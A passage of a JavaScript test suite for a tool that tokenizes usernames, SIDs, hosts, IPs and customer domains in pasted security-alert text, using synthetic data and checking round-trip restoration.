    input: 'The attacker could steal tokens, enabling adversarial account takeover.\nRisk of account lockout and account compromise; account enumeration was seen.\nAccount takeover attempts were blocked. Possible account hijacking.' },
  { name: 'R2.3 a real account after "account" is still a user',
    input: 'account jdoe99 was locked\naccount jdoe99.\nthe account j.smith.\nthe account jsmith was locked',
    gone: ['jdoe99', 'j.smith', 'jsmith'], must: [/^account (USER_\d+) was locked\naccount \1\.\nthe account USER_\d+\.\nthe account USER_\d+ was locked$/] },
  { name: 'R2.3 review: a username at the end of a sentence is still a user',
    input: 'Please reset the password of account dlevi.\nThe alert was triggered by user okatz.\nNo sign-in for username mcohen.\nFailed for login rshapiro.',
    gone: ['dlevi', 'okatz', 'mcohen', 'rshapiro'] },
  { name: 'R2.3 everyday words after "account" stay', exact: true,
    input: 'Disable the account immediately.\nReview the account settings.\nThe account was compromised.' },
  { name: 'R2.3 a saved "takeover" from an older case stops replacing', exact: true,
    pre: [], poison: [['takeover', 'USER']], input: 'enabling adversarial account takeover.' },
  // R2.4 Reference ids (decision 5)
  { name: 'R2.4 XSIAM and ServiceNow ids: ID_REF and GUID, structure kept', input: XSIAM, roundTrip: true,
    gone: ['241000', '30871000', '239000', 'SCTASK0012345', '0123456789abcdef'], check: out => out === XSIAM_OUT ? '' : 'not the expected output' },
  { name: 'R2.4 the SOC\'s own ticket numbers stay', input: 'ContosoContoso - Dana LeviPending Incident #123456\nCortex XSIAM · Malware · Incident #241000\nRelated alerts\n#123458\nSuspicious Process Creation\nOmer Katz · NAI · only in a comment',
    keep: ['Pending Incident #123456\n', '\nRelated alerts\n#123458\n'], must: [/Cortex XSIAM · Malware · Incident #ID_REF_01\n/], mustNot: [/ID_REF_02/] },
  { name: 'R2.4 a SOC panel number that is a known XSIAM id gets its token', input: 'Cortex XSIAM · Malware · Incident #241000\nRelated alerts\n#241000\nSuspicious Process Creation',
    must: [/^Cortex XSIAM · Malware · Incident #ID_REF_01\nRelated alerts\n#ID_REF_01\n/] },
  { name: 'R2.4 next paste of the case keeps the tokens', pre: [XSIAM], input: 'Incident Id: 241000\nSCTASK0012345 was closed\nINCIDENT-239000\nsys_id=0123456789abcdef0123456789abcdef',
    must: [/^Incident Id: ID_REF_01\nID_REF_04 was closed\nINCIDENT-ID_REF_03\nsys_id=GUID_01$/] },
  { name: 'R2.4 the number stays where it is not a reference', input: 'Cortex XSIAM · Malware · Incident #241000\nport 241000 open\n241000 events in 10:24\nError 241000',
    keep: ['port 241000 open', '\n241000 events in 10:24', 'Error 241000'], must: [/Incident #ID_REF_01\n/] },
  { name: 'R2.4 an anchor alone: -caseinfo, and a dash that is not -caseinfo',
    input: 'Open investigation #241000-caseinfo ↗\nIncident Id: 2026-11-06\nIncident Id: 241001-abc\nINCIDENT-239000-2',
    keep: ['Incident Id: 2026-11-06', 'Incident Id: 241001-abc', 'INCIDENT-239000-2'], must: [/^Open investigation #ID_REF_01-caseinfo ↗\n/] },
  { name: 'R2.4 review: the SOC\'s own numbers in other shapes stay', exact: true,
    input: 'Incident ID: 123456\n{"incident_id": 123456, "ticket": "#123456"}\nMicrosoft Defender XDR · Pending Incident #123457\nWe have an open investigation #123458 in Zendesk.' },
  { name: 'R2.4 review: dates, times and amounts after an incident label stay', exact: true,
    input: 'Incident Id\n2026/11/06 10:00\nIncident Id\n2026.11.06\nIncident Id\n1036:22\nCortex XSIAM · Malware · Incident #2026/11/06' },
  { name: 'R2.4 review: a Watch List term inside the XSIAM title does not block it', terms: 'Contoso',
    input: 'Cortex XSIAM · Contoso · Malware · Incident #241000', gone: ['241000', 'Contoso'], must: [/Incident #ID_REF_01$/] },
  { name: 'R2.4 review: an upper-case sys_id comes back as written', roundTrip: true,
    input: 'sys_id=0123456789ABCDEF0123456789ABCDEF', must: [/^sys_id=GUID_01$/] },
  { name: 'R2.4 off with the GUIDs option, like Defender ids', exact: true, opts: { optGuid: false }, input: XSIAM },
  { name: 'R2.4 other ServiceNow numbers and sys_id spellings',
    input: 'RITM0012345, REQ0012346, INC0012347, CHG0012348, TASK0012349\n{"sys_id":"0123456789abcdef0123456789abcdef"}\nnav_to.do?uri=sc_task.do%3Fsys_id%3D0123456789abcdef0123456789abcdef',
    gone: ['RITM0012345', 'REQ0012346', 'INC0012347', 'CHG0012348', 'TASK0012349', '0123456789abcdef'],
    must: [/^ID_REF_01, ID_REF_02, ID_REF_03, ID_REF_04, ID_REF_05\n\{"sys_id":"(GUID_01)"\}\nnav_to\.do\?uri=sc_task\.do%3Fsys_id%3D\1$/] },
  { name: 'R2.4 shapes that only look like references stay', exact: true,
    input: 'SCTASK is the table name; INC12 is too short.\nOpen investigation steps below.\nCortex XSIAM is deployed. Incident # unknown.\nincident-239000 in lower case\ncaseId=12\nKB5012345 installed' },
];

// ---- MDI entity blocks (release R2b, 1.13.13): an MDI SAMR reconnaissance alert with an "Entities - N, Key:Value, …"
// block and XDR host-info blocks. All values are synthetic. SIDs are generated so their digit run passes Luhn, which
// is what made the old card rule split them (about one SID in six).
const luhnOk = d => { let s = 0, alt = false; for(let i = d.length - 1; i >= 0; i--){ let n = +d[i]; if(alt){ n *= 2; if(n > 9) n -= 9; } s += n; alt = !alt; } return s % 10 === 0; };
const cardHit = s => [...s.matchAll(/\b(?:\d[ -]?){13,19}\b/g)].some(m => { const d = m[0].replace(/\D/g, ''); return d.length >= 13 && d.length <= 19 && luhnOk(d); });
const SID_DOMS = [];
for(let i = 0; SID_DOMS.length < 4 && i < 100000; i++){
  const dom = 'S-1-5-21-' + (1100000000 + i * 7919) + '-' + (2200000000 + i * 104729) + '-' + (330000000 + i * 1299709);
  if(cardHit(dom + '-1104') && cardHit(dom + '-502')) SID_DOMS.push(dom);
}
const [SD_A, SD_B, SD_C, SD_D] = SID_DOMS;
const domPart = d => d.slice('S-1-5-21-'.length);
const SID_RE = /^S-1-5-21-SID_\d+-\d+$/;
const SVC_SID = 'S-1-5-80-3139157870-2983391045-3678747466-658725712-1809340420';
const AAD_SID = 'S-1-12-1-1234567890-1234567890-1234567890-1234567890';
const DEV_SHA = '3b1d9f0c7a2e4d58b6c1f0a9e7d2c4b8a5f31e61';
const DEV_SHA2 = '0a1b2c3d4e5f60718293a4b5c6d7e8f901234568';
const DEV_GUID = '7a2e4d58-b6c1-4f0a-9e7d-2c4b8a5f31e6'; // allow-real-looking
const AAD_GUID = '6d1e8f32-0c5b-4a47-9b2f-3e7ca4d1f8b5'; // allow-real-looking
const ENTITIES = 'Entities - 3, Name:jdoe, NTDomain:CONTOSO, UPNSuffix:contoso-corp.local, Sid:' + SD_A + '-1104, AadUserId:' + AAD_GUID + ', IsDomainJoined:true, DisplayName:jdoe, Type:account, 7, Name:krbtgt, NTDomain:CONTOSO, Sid:' + SD_A + '-502, Type:account, 9, HostName:ws-fin-07, DnsDomain:contoso.local, OSFamily:Windows, MdatpDeviceId:' + DEV_SHA + ', LastExternalIpAddress:13, Address:203.0.113.45, Type:host, 13, Address:203.0.113.45, Type:ip, 15, AccountName:jdoe, 16, Name:mlevi2, UPNSuffi';
const tokOfRow = (rows, key) => { const r = rows.find(x => x.key === key.toLowerCase()); return r ? r.token : null; };
const noKeyListInKeys = rows => { const bad = rows.filter(r => /,\s*[a-z][a-z0-9_$]*:/i.test(r.key)); return bad.length ? 'key holds ", key:": ' + bad.map(r => r.key).join(' | ') : ''; };
const MDI_PASTE = ['Alert: User and group membership reconnaissance (SAMR)', 'Source User Name: jdoe', 'Source User Id: ' + SD_A + '-1104', ENTITIES,
  'Id:computer ws-fin-07', 'Target host: ws-fin-07.contoso.local', 'Host info', 'Host Name: ws-fin-07', 'Public IP: 203.0.113.45', 'Private IP: 10.20.30.40', // allow-real-looking
  'Remote IP: 198.51.100.77', 'SenseMachineId: ' + DEV_SHA2, 'Accounts queried: CONTOSO\\krbtgt, CONTOSO\\DefaultAccount, WDAGUtilityAccount, CONTOSO\\Administrator'].join('\n');
const MDI = [
  // 1. The card rule never matches inside an S-1-… shape.
  { name: 'MDI 1: SIDs whose digits pass Luhn are never CARD',
    input: SID_DOMS.map((d, i) => 'Sid: ' + d + '-' + (1104 + i)).join('\n') + '\n' + SID_DOMS.map(d => d + '-502').join(', '),
    gone: SID_DOMS.map(domPart), mustNot: [/CARD_/], must: [/^Sid: S-1-5-21-SID_\d+-1104\nSid: S-1-5-21-SID_\d+-1105\nSid: S-1-5-21-SID_\d+-1106\nSid: S-1-5-21-SID_\d+-1107\n/] },
  { name: 'MDI 1: with the SID option off a Luhn SID stays whole and readable', exact: true, opts: { optSid: false },
    input: 'Source User Id: ' + SD_A + '-1104\nSid:' + SD_B + '-502' },
  // 2. New SID shape: the domain part is the token, the RID stays.
  { name: 'MDI 2: S-1-5-21 domain part is the token, RID readable, one token per domain', roundTrip: true,
    input: 'Sid:' + SD_A + '-1104\nSid:' + SD_A + '-502\nSid:' + SD_B + '-1105\nDomain SID: ' + SD_A,
    gone: [domPart(SD_A), domPart(SD_B)],
    must: [/^Sid:S-1-5-21-(SID_\d+)-1104\nSid:S-1-5-21-\1-502\nSid:S-1-5-21-(?!\1)SID_\d+-1105\nDomain SID: S-1-5-21-\1$/] },
  { name: 'MDI 2: S-1-5-80 and S-1-12-1 stay one whole token; well-known SIDs stay readable', roundTrip: true,
    input: 'Service: ' + SVC_SID + '\nAzure AD: ' + AAD_SID + '\nSystem: S-1-5-18\nAdmins: S-1-5-32-544\nEveryone: S-1-1-0',
    must: [/^Service: SID_\d+\nAzure AD: SID_\d+\nSystem: S-1-5-18\nAdmins: S-1-5-32-544\nEveryone: S-1-1-0$/] },
  { name: 'MDI 2: a mapping saved with an old whole-SID token still restores', poison: [[(SD_A + '-1104').toLowerCase(), 'SID']],
    input: 'Sid:' + SD_A + '-1104', must: [/^Sid:S-1-5-21-SID_\d+-1104$/], mustNot: [/SID_01\b/],
    restoreProbe: 'Old reply: SID_01', restoreExpect: 'Old reply: ' + (SD_A + '-1104').toLowerCase() },
  { name: 'MDI 2: the next paste keeps the domain token', pre: ['Sid:' + SD_A + '-1104'],
    input: 'Source User Id: ' + SD_A + '-1108', must: [/^Source User Id: S-1-5-21-SID_01-1108$/] },
  // 3. Device ids.
  { name: 'MDI 3: device ids after MdatpDeviceId, DeviceId, MachineId, SenseMachineId are GUID with hashes off',
    input: 'MdatpDeviceId:' + DEV_SHA + '\nDeviceId: ' + DEV_GUID + '\n"MachineId":"' + DEV_SHA2 + '"\nSenseMachineId=' + DEV_SHA.replace(/1$/, '2') + '\nFileHash: 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b',
    gone: [DEV_SHA, DEV_GUID, DEV_SHA2, DEV_SHA.replace(/1$/, '2')], keep: ['FileHash: 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b'], mustNot: [/HASH_/],
    must: [/^MdatpDeviceId:GUID_\d+\nDeviceId: GUID_\d+\n"MachineId":"GUID_\d+"\nSenseMachineId=GUID_\d+\n/] },
  { name: 'MDI 3: with the hash option on, a device id is still a GUID token', opts: { optHash: true },
    input: 'MdatpDeviceId:' + DEV_SHA, must: [/^MdatpDeviceId:GUID_\d+$/] },
  // 4. Entities lists: a value ends at the next ", Key:".
  { name: 'MDI 4: an Entities value never swallows the fields after it', input: ENTITIES,
    keep: ['NTDomain:', 'UPNSuffix:', ', Sid:S-1-5-21-SID_', 'AadUserId:GUID_', 'IsDomainJoined:true', 'Type:account, 7, Name:krbtgt', 'HostName:', 'DnsDomain:', 'OSFamily:Windows', 'MdatpDeviceId:GUID_', 'Type:host, 13, Address:', 'Type:ip, 15, AccountName:', ', 16, Name:', ', UPNSuffi'],
    gone: ['jdoe', 'mlevi2', 'CONTOSO', 'contoso-corp', 'ws-fin-07', domPart(SD_A), AAD_GUID, DEV_SHA], check: (out, rows) => noKeyListInKeys(rows) },
  // 5. Account entity names.
  { name: 'MDI 5: N, Name:<value> of an account entity is USER, same token as AccountName and Source User Name',
    input: 'Source User Name: jdoe\n' + ENTITIES + '\n17, Name:noa.bar, Sid:' + SD_B + '-1203\n18, Name:omer7, AadUserId:' + AAD_GUID,
    gone: ['jdoe', 'mlevi2', 'noa.bar', 'omer7'], mustNot: [/NAME_/],
    check: (out, rows) => { const t = tokOfRow(rows, 'jdoe'), m = tokOfRow(rows, 'mlevi2');
      return [!/^USER_\d+$/.test(t || '') && 'jdoe is ' + t, !/^USER_\d+$/.test(m || '') && 'mlevi2 is ' + m,
        !out.startsWith('Source User Name: ' + t + '\nEntities - 3, Name:' + t + ',') && 'Name and Source User Name differ', !out.includes('AccountName:' + t + ',') && 'AccountName differs'].filter(Boolean).join('; '); } },
  { name: 'MDI 5: file and process entities keep their names', exact: true,
    input: 'Entities - 21, Name:svchost.exe, Type:file, 22, Name:report.docx, Type:file, 23, Name:whoami.exe, ProcessId:4412, Type:process, 24, Name:backup.ps1, UPNSuffi' },
  // 6. One account, one token.
  { name: 'MDI 6: Name, AccountName, Source User Name and DisplayName share one USER token; the UPN is linked',
    input: 'Source User Name: dlevi\nEntities - 3, Name:dlevi, NTDomain:CONTOSO, UPNSuffix:contoso-corp.local, DisplayName:dlevi, Type:account, 5, AccountName:dlevi\nUPN: dlevi@contoso-corp.example',
    gone: ['dlevi'], mustNot: [/NAME_/],
    check: (out, rows) => { const t = tokOfRow(rows, 'dlevi'), u = rows.find(r => r.key === 'dlevi@contoso-corp.example');
      const forms = (out.match(/(?:Name|AccountName|DisplayName|Source User Name): ?(USER_\d+)/g) || []).map(s => s.replace(/.*?(USER_\d+)$/, '$1'));
      return [!/^USER_/.test(t || '') && 'dlevi is ' + t, (forms.length !== 4 || new Set(forms).size !== 1) && 'forms: ' + forms.join(','),
        !(u && /^USER_/.test(u.token) && (u.token === t || u.related === t)) && 'UPN not USER linked to ' + t + ': ' + JSON.stringify(u)].filter(Boolean).join('; '); } },
  { name: 'MDI 6: two names with one SID are linked; domain\\user shares the token; a UPN is linked (Restore)',
    input: 'Source User Name: jdoe\nSource User Id: ' + SD_A + '-1104\nEntities - 3, Name:john.doe, Sid:' + SD_A + '-1104, Type:account, 4, Name:mlevi, Sid:' + SD_A + '-1105, Type:account, 5, Name:noa.bar, Sid:' + SD_A + '-1106, Type:account\nSource User Name: CONTOSO\\mlevi\nSource User Id: ' + SD_A + '-1105\nSource User Name: noa.bar@partner-mail.example\nSource User Id: ' + SD_A + '-1106',
    gone: ['jdoe', 'john.doe', 'mlevi', 'noa.bar'],
    check: (out, rows) => { const j = rows.find(r => r.key === 'jdoe'), jd = rows.find(r => r.key === 'john.doe');
      const m = tokOfRow(rows, 'mlevi'), dm = tokOfRow(rows, 'contoso\\mlevi'), n = tokOfRow(rows, 'noa.bar'), un = tokOfRow(rows, 'noa.bar@partner-mail.example');
      return [!(j && jd && j.token !== jd.token && (j.related === jd.token || jd.related === j.token)) && 'jdoe / john.doe not linked as related: ' + JSON.stringify([j, jd]),
        !(m && m === dm) && 'mlevi ' + m + ' vs CONTOSO\\mlevi ' + dm,
        !(n && un && n !== un && (rows.find(r => r.key === 'noa.bar@partner-mail.example') || {}).related) && 'UPN not its own linked token: ' + n + ' / ' + un].filter(Boolean).join('; '); } },
  // 7. Host FQDNs.
  { name: 'MDI 7: a dotted name whose first label is a known host is HOST.DOMAIN with the DnsDomain token',
    input: 'Entities - 9, HostName:ws-fin-07, DnsDomain:contoso.local, OSFamily:Windows, Type:host\nTarget host: ws-fin-07.contoso.local\nId:computer srv-app-12\nResolved: srv-app-12.contoso.local and mail.contoso.local',
    gone: ['ws-fin-07', 'srv-app-12', 'contoso.local'],
    check: (out, rows) => { const d = tokOfRow(rows, 'contoso.local'), h = tokOfRow(rows, 'ws-fin-07'), s = tokOfRow(rows, 'srv-app-12');
      return [!/^HOST_/.test(h || '') && 'ws-fin-07 is ' + h, !/^HOST_/.test(s || '') && 'srv-app-12 is ' + s, !/^DOMAIN_/.test(d || '') && 'contoso.local is ' + d,
        !out.includes('Target host: ' + h + '.' + d) && 'FQDN not split', !out.includes('Resolved: ' + s + '.' + d + ' and ' + d) && !out.includes('Resolved: ' + s + '.' + d + ' and DOMAIN_') && 'srv FQDN not split',
        rows.some(r => r.key === 'mail' && /^HOST_/.test(r.token)) && 'mail became a host'].filter(Boolean).join('; '); } },
  // 8. Built-in accounts.
  { name: 'MDI 8: krbtgt, DefaultAccount, WDAGUtilityAccount, Administrator and Guest stay readable in every form',
    input: 'Entities - 7, Name:krbtgt, NTDomain:CONTOSO, Sid:' + SD_A + '-502, Type:account, 8, AccountName:DefaultAccount\nSource User Name: WDAGUtilityAccount\nAccount Name: krbtgt\nAccounts: CONTOSO\\krbtgt, CONTOSO\\DefaultAccount, CONTOSO\\WDAGUtilityAccount, CONTOSO\\Administrator, CONTOSO\\Guest, krbtgt@contoso.example',
    keep: ['Name:krbtgt,', 'AccountName:DefaultAccount', 'Source User Name: WDAGUtilityAccount', 'Account Name: krbtgt', '\\krbtgt,', '\\DefaultAccount,', '\\WDAGUtilityAccount,', '\\Administrator,', '\\Guest,'],
    gone: ['CONTOSO'], must: [/Accounts: DOMAIN_(\d+)\\krbtgt, DOMAIN_\1\\DefaultAccount/] },
  { name: 'MDI 8: a built-in name saved by an older case stops replacing', poison: [['krbtgt', 'USER'], ['defaultaccount', 'USER']],
    input: 'Account Name: krbtgt\nSource User Name: DefaultAccount', exact: true },
  // 9. Customer external IPs.
  { name: 'MDI 9: Public IP and LastExternalIpAddress are IP_EXT by default, the same token everywhere; IOCs stay',
    input: 'Host info\nHost Name: ws-fin-07\nPublic IP: 203.0.113.45\nPrivate IP: 10.20.30.40\nEntities - 9, HostName:ws-fin-07, LastExternalIpAddress:13, Address:198.51.100.23, Type:host, 13, Address:198.51.100.23, Type:ip\nOutbound from 203.0.113.45 and 198.51.100.23 to 198.51.100.77\nRemote IP: 203.0.113.99', // allow-real-looking
    gone: ['203.0.113.45', '198.51.100.23'], keep: ['198.51.100.77', '203.0.113.99'],
    check: (out, rows) => { const a = tokOfRow(rows, '203.0.113.45'), b = tokOfRow(rows, '198.51.100.23');
      return [!/^IP_EXT_/.test(a || '') && 'Public IP is ' + a, !/^IP_EXT_/.test(b || '') && 'entity IP is ' + b, a === b && 'two IPs share a token',
        (out.split(a).length !== 3 || out.split(b).length !== 4) && 'not the same token everywhere'].filter(Boolean).join('; '); } },
  // 10. Regression of R1.1: UPNSuffix with the org known.
  { name: 'MDI 10: with the org known, UPNSuffix:<org>-corp.<tld> is one whole DOMAIN token',
    input: 'Customer: Contoso\nEntities - 3, Name:jdoe, UPNSuffix:contoso-corp.local, Type:account, 4, Name:mlevi, UPNSuffix:contoso-corp.com, Type:account\nUPN suffix: contoso-corp.local',
    gone: ['contoso-corp'], mustNot: [/ORG_\d+-corp/], must: [/UPNSuffix:DOMAIN_\d+, Type:account, 4, Name:USER_\d+, UPNSuffix:DOMAIN_\d+, Type:account/] },
  // The whole paste, the way it is pasted, and Restore.
  { name: 'MDI paste: nothing customer-shaped survives, no CARD, Restore round trip', input: MDI_PASTE, roundTrip: true,
    gone: ['jdoe', 'mlevi2', 'ws-fin-07', 'contoso', domPart(SD_A), AAD_GUID, DEV_SHA, DEV_SHA2, '203.0.113.45', '10.20.30.40'], // allow-real-looking
    keep: ['krbtgt', 'DefaultAccount', 'WDAGUtilityAccount', 'Administrator', '198.51.100.77', 'Type:account', 'Remote IP: 198.51.100.77'],
    mustNot: [/CARD_/, /NAME_/], check: (out, rows) => noKeyListInKeys(rows) },
  // Cases from the independent review before shipping.
  { name: 'MDI review: "Last, First" before the next field stays one value', input: 'Account Name: Smith, Jane, Department:Sales, Office:NYC\nDisplay Name: Doe, John, Title:Manager, Dept:IT',
    gone: ['Smith', 'Jane', 'Doe', 'John'], check: (out, rows) => [!tokOfRow(rows, 'smith, jane') && 'smith, jane is not one value', !tokOfRow(rows, 'doe, john') && 'doe, john is not one value'].filter(Boolean).join('; ') },
  { name: 'MDI review: an Entities list with no space after the commas', input: 'Entities -3,Name:jdoe,NTDomain:CONTOSO,Sid:' + SD_C + '-1105,Type:account\nEntities - 4, Name:okatz,NTDomain:CONTOSO, Type:account',
    gone: ['jdoe', 'okatz', 'CONTOSO', domPart(SD_C)], keep: [',Sid:S-1-5-21-SID_', ',Type:account', ', Type:account'], check: (out, rows) => noKeyListInKeys(rows) },
  { name: 'MDI review: the UPN of an entity account stays its own token, linked, and Restore gives both back', roundTrip: true,
    input: 'Entities - 3, Name:jdoe, UPNSuffix:contoso-corp.local, Type:account\nUPN: jdoe@contoso-corp.local', // allow-real-looking
    gone: ['jdoe'], check: (out, rows) => { const t = tokOfRow(rows, 'jdoe'), u = rows.find(r => r.key === 'jdoe@contoso-corp.local'); // allow-real-looking
      return u && u.token !== t && u.related === t ? '' : 'UPN ' + JSON.stringify(u) + ' vs ' + t; } },
  { name: 'MDI review: a Public IP outside a host-info block is an IOC and stays', exact: true,
    input: 'Attacker details\nPublic IP: 198.51.100.66\nCountry: RU\nBlocked connection to 198.51.100.66 on fw' },
  { name: 'MDI review: Public IP in a block with a Host Name row, no heading', input: 'Device: endpoint\nHost Name: ws-fin-08\nPublic IP: 203.0.113.46\nOS: Windows 11',
    gone: ['203.0.113.46'], must: [/Public IP: IP_EXT_\d+/] },
  { name: 'MDI review: a DnsDomain whose first label is the host name stays one DOMAIN token', roundTrip: true,
    input: 'Entities - 1, HostName:CORP, DnsDomain:corp.contoso.local, Type:host\nfqdn corp.contoso.local',
    gone: ['corp.contoso.local'], must: [/DnsDomain:(DOMAIN_\d+), Type:host\nfqdn \1$/] },
  { name: 'MDI review: an alert title next to a Sid is not an account', input: 'Alert, Name:Suspicious SAMR query, Sid:' + SD_D + '-500, Severity:High',
    keep: ['Name:Suspicious SAMR query,', 'Severity:High'], mustNot: [/USER_/] },
  { name: 'MDI review: device id labels with a dash or a note in brackets', input: 'Machine ID - ' + DEV_SHA + '\nDevice ID (MDE): ' + DEV_SHA2,
    gone: [DEV_SHA, DEV_SHA2], must: [/^Machine ID - GUID_\d+\nDevice ID \(MDE\): GUID_\d+$/] },
  { name: 'MDI review: krbtgt with a suffix stays readable, and a lower-case SID keeps its case', roundTrip: true,
    input: 'Account Name: krbtgt_AzureAD\nSource User Name: krbtgt_12345\nCONTOSO\\krbtgt_AzureAD\nsid ' + SD_A.toLowerCase() + '-1104',
    keep: ['Account Name: krbtgt_AzureAD', 'Source User Name: krbtgt_12345', '\\krbtgt_AzureAD'], must: [/sid s-1-5-21-SID_\d+-1104$/] },
  { name: 'MDI review: a card right after a SID is still a card', input: 'Sid ' + SD_A + '-502 4111111111111111',
    gone: ['4111111111111111', domPart(SD_A)], must: [/^Sid S-1-5-21-SID_\d+-502 CARD_\d+$/] },
];

// Release R5 (1.14.1, 7 Nov 2026): the "External domains" checkbox (#optExtDomain, docs/ROADMAP.md R5). On by default:
// every domain is tokenized as in 1.14.0. Off, during an investigation: a domain that is not the customer's stays
// readable, an address at one keeps its domain (USER_05@phish-verify.example) and a link on one stays whole.
// All values are synthetic; emails stay on example domains. `opts: EXT_OFF` turns the checkbox off for the case,
// its `pre` pastes and its `poison` map; the loop puts it back afterwards.
const EXT_OFF = { optExtDomain: false };
const EXT_SEED = 'Customer: Contoso\nUPNSuffix: contoso-corp.local\nSource account: dana.levi@contoso-hq.example\nSender: billing@phish-verify.example\n' +
  'Clicked URL: https://login-verify-portal.net/secure/session/verify?id=7Hq2LmX9pR4sT8vW\nDNS query to update-cdn-check.com from CONTOSO\\dana.levi on SRV-APP-01\nMail relay: mx1.contoso-corp.com';
// The output of 1.14.0 for the seed, with the checkbox on (the default) it must not change.
const EXT_SEED_ON = 'Customer: ORG_01\nUPNSuffix: DOMAIN_01\nSource account: USER_01\nSender: USER_02\n' +
  'Clicked URL: https://DOMAIN_02/secure/session/verify?id=7Hq2LmX9pR4sT8vW\nDNS query to DOMAIN_03 from ORG_01\\USER_03 on HOST_01\nMail relay: DOMAIN_04';
const exactRe = s => new RegExp('^' + s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') + '$');
const EXT_LINK = 'https://login-verify-portal.net/secure/session/verify?id=7Hq2LmX9pR4sT8vW';
const EXT = [
  // The seed of the brief.
  { name: 'EXT seed, off: external domain and link byte for byte, sender USER_nn@domain, the customer tokenized as today', opts: EXT_OFF, input: EXT_SEED,
    keep: ['DNS query to update-cdn-check.com from ', 'Clicked URL: ' + EXT_LINK + '\n', '@phish-verify.example\n'],
    gone: ['Contoso', 'contoso-corp', 'dana.levi', 'contoso-hq', 'mx1', 'SRV-APP-01', 'billing'],
    must: [/^Customer: ORG_01\nUPNSuffix: DOMAIN_01\nSource account: USER_01\nSender: USER_02@phish-verify\.example\nClicked URL: https:\/\/login-verify-portal\.net\/secure\/session\/verify\?id=7Hq2LmX9pR4sT8vW\nDNS query to update-cdn-check\.com from ORG_01\\USER_03 on HOST_01\nMail relay: DOMAIN_\d+$/],
    check: (out, rows) => [tokOfRow(rows, 'update-cdn-check.com') && 'update-cdn-check.com was minted', tokOfRow(rows, 'login-verify-portal.net') && 'the link host was minted',
      tokOfRow(rows, 'billing@phish-verify.example') !== 'USER_02' && 'the token stands for the whole address: ' + tokOfRow(rows, 'billing@phish-verify.example')].filter(Boolean).join('; ') },
  { name: 'EXT seed, on (the default): the output equals 1.14.0', input: EXT_SEED, must: [exactRe(EXT_SEED_ON)] },
  { name: 'EXT seed, on: the sweep and a saved external domain work as before', poison: [['update-cdn-check.xyz', 'DOMAIN']],
    input: 'Beacon to update-cdn-check.xyz', must: [/^Beacon to DOMAIN_01$/] },
  // Restore and the next paste.
  { name: 'EXT Restore gives back the whole address; the next paste keeps the token', opts: EXT_OFF, pre: [EXT_SEED],
    input: 'Reply from billing@phish-verify.example to dana.levi@contoso-hq.example', must: [/^Reply from USER_02@phish-verify\.example to USER_01$/],
    restoreProbe: 'USER_02@phish-verify.example sent it; USER_02 again; USER_02@Phish-Verify.example; USER_01',
    restoreExpect: 'billing@phish-verify.example sent it; billing@phish-verify.example again; billing@phish-verify.example; dana.levi@contoso-hq.example' },
  { name: 'EXT round trip off: Restore gives back the text, sanitizing the output again changes nothing', opts: EXT_OFF, roundTrip: true,
    input: 'customer: contoso\nsender: billing@phish-verify.example\nsource account: dana.levi@contoso-hq.example\nclicked https://login-verify-portal.net/secure/session/verify?id=7hq2\n' +
      'dns query to update-cdn-check.com from host srv-app-01\nencoded: user=billing%40phish-verify.example&next=1',
    must: [/sender: USER_(\d+)@phish-verify\.example\n/, /encoded: user=USER_\d+%40phish-verify\.example&next=1$/], gone: ['billing', 'dana.levi', 'srv-app-01'] },
  { name: 'EXT the same address keeps one token with the checkbox on and off', pre: ['Sender: billing@phish-verify.example'], opts: EXT_OFF,
    input: 'From: billing@phish-verify.example', must: [/^From: USER_01@phish-verify\.example$/] },
  // The sweep and values saved by an earlier paste with the checkbox on.
  { name: 'EXT sweep: a domain saved with the checkbox on stays readable once off, and still restores', opts: EXT_OFF,
    poison: [['update-cdn-check.com', 'DOMAIN'], ['update-cdn-check.xyz', 'DOMAIN']],
    input: 'DNS query to update-cdn-check.com\nBeacon to update-cdn-check.xyz\nhttps://update-cdn-check.com/payload/stage2.bin', exact: true,
    restoreProbe: 'DOMAIN_01 and DOMAIN_02', restoreExpect: 'update-cdn-check.com and update-cdn-check.xyz',
    check: (out, rows) => tokOfRow(rows, 'update-cdn-check.com') === 'DOMAIN_01' ? '' : 'the saved mapping was dropped' },
  { name: 'EXT sweep: an address saved whole with the checkbox on keeps its token and shows its domain', opts: EXT_OFF,
    poison: [['billing@phish-verify.example', 'USER']], input: 'Sender: billing@phish-verify.example', must: [/^Sender: USER_01@phish-verify\.example$/] },
  { name: 'EXT sweep with the Emails option off: a known address still shows only its domain', opts: { optExtDomain: false, optEmail: false },
    poison: [['billing@phish-verify.example', 'USER']], input: 'Sender: billing@phish-verify.example', must: [/^Sender: USER_01@phish-verify\.example$/] },
  { name: 'EXT sweep: a customer domain saved by an earlier paste is still replaced', opts: EXT_OFF, pre: ['Customer: Contoso\nMail relay: mx1.contoso-corp.com'],
    input: 'Relay mx1.contoso-corp.com again', must: [/^Relay DOMAIN_\d+ again$/] },
  // Identity merges.
  // The first paste of a case links, not merges, an address whose domain the same paste only names in a label (as in 1.14.0),
  // so the case starts with a paste that names the domain: then the internal address merges and the external one must not.
  { name: 'EXT an external address is never merged with an internal account of the same local part', opts: EXT_OFF,
    pre: ['Account Domain: CONTOSO\nlogon CONTOSO\\dana.levi'],
    input: 'Account Domain: CONTOSO\nlogon CONTOSO\\dana.levi\ninternal dana.levi@contoso.example\nsender dana.levi@phish-verify.example',
    gone: ['dana.levi'], restoreProbe: 'sender USER_03@phish-verify.example', restoreExpect: 'sender dana.levi@phish-verify.example',
    check: (out, rows) => { const du = tokOfRow(rows, 'contoso\\dana.levi'), inn = tokOfRow(rows, 'dana.levi@contoso.example'), ext = tokOfRow(rows, 'dana.levi@phish-verify.example');
      return [!/^USER_/.test(du || '') && 'domain\\user is ' + du, inn !== du && 'the internal address was not merged: ' + inn + ' vs ' + du,
        (!ext || ext === du) && 'the external address merged into ' + du, !out.includes('sender ' + ext + '@phish-verify.example') && 'sender shape'].filter(Boolean).join('; '); } },
  // What stays the customer's, whatever the checkbox says.
  { name: 'EXT customer: a domain holding the org name, also glued, stays tokenized', opts: EXT_OFF,
    input: 'Customer: Contoso\nLogin page: https://contoso-login.verify-account.net/sso\nRelay contosogroup-mail.com\nit@contoso-hq.example',
    gone: ['contoso-login', 'contosogroup', 'contoso-hq', 'Contoso'], mustNot: [/@contoso/i] },
  { name: 'EXT customer: internal endings stay tokenized', opts: EXT_OFF,
    input: 'fs01.files.internal wpad.corp.lan nas.priv svc@backup.internal printer.home dc.contoso.local', // allow-real-looking
